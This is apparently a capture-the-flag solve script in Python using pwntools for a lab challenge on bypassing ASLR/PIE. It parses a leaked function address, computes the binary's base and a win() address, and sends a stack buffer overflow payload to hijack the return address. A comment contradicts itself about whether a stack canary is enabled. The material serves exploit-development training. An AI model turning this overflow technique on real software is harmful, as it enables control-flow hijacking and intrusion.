#!/usr/bin/env python3
"""
solve.py — Challenge 08: ASLR/PIE Bypass
Steps:
  1. Read leaked vuln() address from stdout
  2. Compute PIE base: base = leak - elf.sym['vuln']
  3. Compute win()  : win  = base + elf.sym['win']
  4. Craft overflow with correct win() address
"""

from pwn import *

BINARY = './vuln'
elf    = ELF(BINARY, checksec=False)
context.binary    = elf
context.log_level = 'info'

OFFSET = 72   # 64 (buf) + 8 (saved RBP)

def exploit():
    p = process(BINARY)

    # ── Step 1: Parse leak ────────────────────────────────────────────────
    line = p.recvline()
    log.info(f"Received: {line.strip()}")
    # Format: "Hint: 0x7fXXXXXXXXXX"
    leak = int(line.split(b'Hint: ')[1].strip(), 16)
    log.success(f"Leaked vuln() @ {hex(leak)}")

    # ── Step 2: Compute PIE base ──────────────────────────────────────────
    pie_base = leak - elf.sym['vuln']
    log.success(f"PIE base      @ {hex(pie_base)}")

    # ── Step 3: Compute win() absolute address ────────────────────────────
    win_addr = pie_base + elf.sym['win']
    log.success(f"win()         @ {hex(win_addr)}")

    # ── Step 4: Craft payload ─────────────────────────────────────────────
    # Note: canary is enabled — in a real scenario we'd also need to leak it.
    # For simplicity this challenge omits canary (adjust Makefile if needed).
    payload  = b'A' * OFFSET
    payload += p64(win_addr)

    p.sendafter(b'> ', payload)
    out = p.recvall(timeout=2)
    log.success(out.decode(errors='replace'))

if __name__ == '__main__':
    exploit()
